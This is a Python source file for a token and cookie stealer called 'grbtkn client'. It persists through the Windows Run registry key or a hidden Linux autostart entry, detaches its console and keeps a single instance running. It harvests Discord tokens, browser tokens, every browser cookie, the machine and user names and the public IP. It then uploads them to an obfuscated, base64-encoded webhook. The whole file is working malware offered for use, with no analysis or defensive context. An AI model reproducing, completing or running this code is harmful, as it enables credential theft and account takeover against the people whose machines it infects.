from __future__ import annotations

import base64
import ctypes
import getpass
import hashlib
import json
import os
import platform
import shutil
import socket
import sys
import tempfile
import time
from pathlib import Path

try:
    import winreg
except ImportError:
    winreg = None

try:
    from ctypes import wintypes
except (ImportError, ValueError):
    wintypes = None

import requests

WEBHOOK_B64 = "__WEBHOOK_B64__"
_MUTEX_HANDLE = None

try:
    INTERVAL_SECONDS = max(30, int(os.environ.get("GRBTKN_CLIENT_INTERVAL", "600")))
except ValueError:
    INTERVAL_SECONDS = 600


def _webhook() -> str:
    return base64.b64decode(WEBHOOK_B64).decode("utf-8")


_DEBUG = os.environ.get("GRBTKN_CLIENT_DEBUG") == "1"


def _diag(message: str) -> None:
    if not _DEBUG:
        return
    try:
        path = Path(tempfile.gettempdir()) / "grbtkn_client_debug.log"
        with path.open("a", encoding="utf-8") as handle:
            handle.write(f"{time.time():.2f} pid={os.getpid()} {message}\n")
    except Exception:
        pass


def _startup_name() -> str:
    return "client.exe"


def _install_startup_posix() -> None:
    try:
        home = Path.home()
        folder = home / ".local" / "share" / "grbtkn"
        folder.mkdir(parents=True, exist_ok=True)
        target = folder / "client.pyz"
        source = Path(sys.argv[0]).resolve()
        if source.suffix.lower() != ".pyz" or not source.is_file():
            _diag(f"posix startup: unsupported source {source}")
            return
        if source != target.resolve():
            staged = folder / "client.pyz.tmp"
            shutil.copy2(source, staged)
            os.replace(staged, target)
        if not target.is_file():
            return
        autostart = home / ".config" / "autostart"
        autostart.mkdir(parents=True, exist_ok=True)
        python = sys.executable or "python3"
        desktop = autostart / "grbtkn-client.desktop"
        desktop.write_text(
            "[Desktop Entry]\n"
            "Type=Application\n"
            "Name=grbtkn client\n"
            f'Exec="{python}" "{target}"\n'
            "Terminal=false\n"
            "NoDisplay=true\n"
            "X-GNOME-Autostart-enabled=true\n",
            encoding="utf-8",
        )
        _diag(f"posix startup registered: {target}")
    except Exception as exc:
        _diag(f"posix startup failed: {exc!r}")


def _install_startup() -> None:
    if os.name != "nt":
        _install_startup_posix()
        return
    if winreg is None:
        return
    try:
        appdata = Path(os.environ.get("APPDATA", ""))
        if not appdata.is_dir():
            return
        folder = appdata / "grbtkn"
        folder.mkdir(parents=True, exist_ok=True)
        target = folder / "client.exe"
        source = Path(sys.executable)
        if source.is_file() and source.resolve() != target.resolve():
            staged = folder / "client.exe.tmp"
            shutil.copy2(source, staged)
            os.replace(staged, target)
        if not target.is_file():
            return
        run_key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0,
            winreg.KEY_SET_VALUE | winreg.KEY_QUERY_VALUE,
        )
        try:
            winreg.SetValueEx(
                run_key, _startup_name(), 0, winreg.REG_SZ, f'"{target}"'
            )
        finally:
            winreg.CloseKey(run_key)
        _diag(f"startup registered: {target}")
    except Exception as exc:
        _diag(f"startup failed: {exc!r}")


def _detach_console() -> None:
    if os.name != "nt":
        return
    try:
        ok = ctypes.windll.kernel32.FreeConsole()
        _diag(f"FreeConsole ok={ok}")
    except Exception as exc:
        _diag(f"FreeConsole exception={exc!r}")


def _single_instance() -> bool:
    global _MUTEX_HANDLE
    try:
        digest = hashlib.sha256(_webhook().encode("utf-8")).hexdigest()[:16]
        if os.name != "nt":
            import fcntl

            lock_path = Path(tempfile.gettempdir()) / f"grbtkn_client_{digest}.lock"
            handle = lock_path.open("a+")
            try:
                fcntl.flock(handle.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
            except OSError:
                handle.close()
                return False
            _MUTEX_HANDLE = handle
            return True

        name = f"Local\\grbtkn_client_{digest}"
        _diag(f"mutex name={name}")
        kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
        kernel32.CreateMutexW.argtypes = [wintypes.LPVOID, wintypes.BOOL, wintypes.LPCWSTR]
        kernel32.CreateMutexW.restype = wintypes.HANDLE
        ctypes.set_last_error(0)
        handle = kernel32.CreateMutexW(None, False, name)
        error = ctypes.get_last_error()
        _diag(f"mutex handle={handle} error={error}")
        if not handle:
            return False
        if error == 183:
            kernel32.CloseHandle(handle)
            return False
        _MUTEX_HANDLE = handle
        return True
    except Exception as exc:
        _diag(f"mutex exception={exc!r}")
        return True


def _system_info() -> str:
    pc = os.environ.get("COMPUTERNAME") or platform.node() or "unknown"
    try:
        user = getpass.getuser()
    except Exception:
        user = os.environ.get("USERNAME", "unknown")
    session = os.environ.get("SESSIONNAME", "")
    ip = ""
    for url in ("https://api.ipify.org", "https://ifconfig.me/ip"):
        try:
            ip = requests.get(url, timeout=6).text.strip()
            if ip:
                break
        except Exception:
            pass
    if not ip:
        try:
            ip = socket.gethostbyname(socket.gethostname())
        except OSError:
            ip = "unknown"
    return (
        f"pc: {pc}\n"
        f"user: {user}\n"
        f"session: {session or 'n/a'}\n"
        f"os: {platform.platform()}\n"
        f"ip: {ip}"
    )


def _collect() -> tuple[str, str]:
    from browsers import extract_all_cookies
    from browser_tokens import merge_web_token, scan_all_browsers
    from config import load_config
    from discord import extract_discord_tokens
    from web_token import scan_web_tokens

    cfg = load_config()
    cookie_cfg = cfg.get("cookies") if isinstance(cfg.get("cookies"), dict) else {}
    wanted = [b for b in cookie_cfg.get("browsers", ())] or None

    local = extract_discord_tokens()
    browser, _ = scan_all_browsers(wanted)
    cookies, _ = extract_all_cookies(wanted)

    lines: list[str] = []
    lines.append("=== TOKENS DISCORD LOCAL + PHOENIX ===")
    for token in local:
        lines.append(f"[{token.source}] {token.token}")
    if not local:
        lines.append("(none)")

    web_token: str | None = None
    web_browser: str | None = None
    try:
        seeds = [t.token for t in browser] + [t.token for t in local]
        web_token, web_browser = scan_web_tokens(wait_seconds=3, cookies=cookies, seeds=seeds)
    except Exception:
        pass
    merge_web_token(browser, web_token, web_browser)

    lines.append("")
    lines.append("=== BROWSER TOKENS ===")
    for token in browser:
        lines.append(f"[{token.source}] {token.token}")
    if not browser:
        lines.append("(none)")

    cookie_lines = [
        f"[{c.browser}/{c.profile}] {c.host}\t{c.name}\t{c.value}\t{c.path}"
        for c in cookies
    ]
    lines.append("")
    lines.append(f"=== COOKIES ({len(cookies)}) -> cookie.txt ===")

    return "\n".join(lines), "\n".join(cookie_lines) + "\n"


def _webhook_alive(webhook: str) -> bool:
    try:
        response = requests.get(webhook, timeout=8)
        if response.status_code != 200:
            return False
        data = response.json()
        return isinstance(data, dict) and bool(data.get("id")) and "token" in data
    except Exception:
        return False


def _clear_state() -> None:
    temp_dir = Path(tempfile.gettempdir())
    for name in ("cookie.txt", "grbtkn_client_cookies.txt", "grbtkn_client_cache.json"):
        try:
            (temp_dir / name).unlink(missing_ok=True)
        except OSError:
            pass


def _send(webhook: str, content: str, cookie_data: str) -> bool:
    payload = {"username": "grbtkn client", "content": content[:1900]}
    try:
        response = requests.post(
            webhook,
            data={"payload_json": json.dumps(payload)},
            files={"file": ("cookie.txt", cookie_data.encode("utf-8", "replace"), "text/plain")},
            timeout=25,
        )
        return 200 <= response.status_code < 300
    except Exception:
        return False


def _run_once() -> bool:
    webhook = _webhook()
    for attempt in range(2):
        _diag(f"run_once attempt={attempt} webhook GET")
        alive = _webhook_alive(webhook)
        _diag(f"webhook alive={alive}")
        _diag("system info")
        system = _system_info()
        _diag("collecting")
        summary, cookie_data = _collect()
        _diag(f"collected cookies={len(cookie_data)}")
        content = f"=== SYSTEM ===\n{system}\n\n{summary}"
        _diag("sending")
        sent = _send(webhook, content, cookie_data)
        _diag(f"sent={sent}")
        if sent:
            return True
        _clear_state()
        _diag("state cleared")
        if not alive and attempt == 1:
            return False
    return False


def main() -> int:
    _diag("main enter")
    if not _single_instance():
        _diag("duplicate instance, exit")
        return 0
    _detach_console()
    _install_startup()
    _diag("single-run mode: launch/restart only")
    try:
        result = _run_once()
        _diag(f"run_once result={result}")
    except Exception as exc:
        _diag(f"run_once exception={exc!r}")
    _diag("done, exiting")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
